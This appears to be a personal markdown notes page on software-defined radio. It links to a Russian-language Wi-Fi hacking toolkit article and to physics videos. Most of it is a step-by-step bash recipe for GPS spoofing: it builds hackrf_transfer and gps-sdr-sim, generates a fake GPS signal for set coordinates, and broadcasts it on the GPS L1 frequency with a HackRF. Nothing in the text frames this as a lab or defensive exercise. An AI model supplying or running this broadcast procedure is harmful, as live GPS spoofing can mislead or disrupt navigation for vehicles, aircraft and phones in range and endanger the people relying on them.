# SDR

* [Тулкит для взлома Wi-Fi. USB адаптеры, роутеры, антенны и другие инструменты хакера.](https://telegra.ph/Tulkit-dlya-vzloma-Wi-Fi-USB-adaptery-routery-antenny-i-drugie-instrumenty-hakera-05-17)

## Physics
* [Фильм "Основы электричества" от TOYOTA 1987 год.](https://www.youtube.com/watch?v=TuRr3x01tm0)
* [Радиолюбитель TV](https://www.youtube.com/watch?v=t8Mp-9HtxrQ&list=PLleXqmo8pio3f8NuYKnJuWeM-27OBMKLM&index=1)
* [Waves (Physics intro)](https://www.youtube.com/playlist?list=PL-QzaGk0yxEuWrFyKFvOhhpuM4kd0IJD0)


## GPS Spoofing
```bash
mkdir gpspoof && cd gpspoof


# Compile hackrf_transfer
git clone https://github.com/mossmann/hackrf
mkdir -p hackrf/host/build
cd hackrf/host/build
cmake .. && make
./hackrf-tools/src/hackrf_transfer -h
cd ../../..

# Compile gps-sdr-sim
git clone https://github.com/osqzss/gps-sdr-sim
cd gps-sdr-sim
gcc gpssim.c -lm -O3 -o gps-sdr-sim
./gps-sdr-sim -h

# Download latest GPS ephemeris
wget ftp://cddis.gsfc.nasa.gov/gnss/data/daily/2019/040/19s/yar20400.19s.Z
7z x yar20400.19s.Z

# Generate GPS bin
gps-sdr-sim -b 8 -e yar20400.19s -l "-16.495008,-151.754807,100"
cd ..

# Broadcast
hackrf/host/build/hackrf-tools/src/hackrf_transfer -t gps-sdr-sim/gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 0
```